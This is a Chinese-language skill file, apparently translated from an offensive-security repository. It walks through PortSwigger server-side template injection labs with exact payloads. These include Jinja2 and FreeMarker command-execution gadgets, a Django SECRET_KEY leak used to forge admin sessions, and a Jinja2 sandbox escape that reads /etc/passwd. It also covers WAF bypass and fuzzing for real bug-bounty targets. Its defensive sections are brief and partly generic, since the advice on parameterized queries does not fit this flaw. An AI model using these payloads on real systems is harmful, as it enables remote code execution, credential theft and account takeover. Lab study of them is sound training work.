---
name: Server-Side Template Injection — Complete Deep Dive
title: 服务端模板注入 —— 完整深度剖析
description: 完整的 PortSwigger 深度剖析，包含针对每种实验变体的精确 Payload，涵盖零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/ssti/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 服务端模板注入 —— 完整深度剖析

> **深度剖析实验手册** —— 覆盖每种 PortSwigger 实验变体，包含精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实环境中的漏洞赏金狩猎
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 模糊测试过滤器、绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：基础 SSTI 🟡 从业者
```
{{7*7}}
```
如果输出为 `49` → 确认存在模板注入。识别引擎：
- `{{7*'7'}}` → `7777777` = Jinja2/Twig
- `{{7*'7'}}` → `49` = Twig
- `${7*7}` → FreeMarker
- `<%= 7*7 %>` → ERB (Ruby)
---

### 实验 2：基础 SSTI 代码上下文 🟡 从业者
```
blog-post-author-display=user.name}}{%import+os%}{{os.popen('whoami').read()}}
```
跳出表达式上下文，导入 os 模块，执行命令。
---

### 实验 3：利用文档的 SSTI 🟡 从业者
阅读模板引擎文档以找到危险方法：
- Jinja2：`{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`
- FreeMarker：`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`
---

### 实验 4：未知语言的已公开利用 🟡 从业者
```
wrtz{{#with "s" as |string|}}
  {{#with "e"}}
    {{this}}
  {{/with}}
{{/with}}
```
识别为 Handlebars，然后使用已公开的 RCE gadget。
---

### 实验 5：通过用户对象的信息泄露 🟡 从业者
```
{{settings.SECRET_KEY}}
```
Django：访问 settings 对象 → 提取 SECRET_KEY → 伪造会话 Cookie → 获得管理员访问权限。
---

### 实验 6：沙箱环境 🔴 专家
绕过 Jinja2 沙箱：
```python
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}
```
遍历 MRO 链以找到 `file` 类或 `subprocess.Popen`。
---

### 实验 7：自定义利用 🔴 专家
需要构建自定义 gadget 链。通过 `{{self.__class__.__mro__}}` 分析可用对象，并在对象图中找到通向代码执行的路径。


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建用于掩盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 搜索新的绕过方式
4. 与其他漏洞串联以提升权限
5. 尝试编码变体：URL、双重 URL、unicode、hex


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础字符串匹配型 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行清洗并严格类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger 实验](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/ssti/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
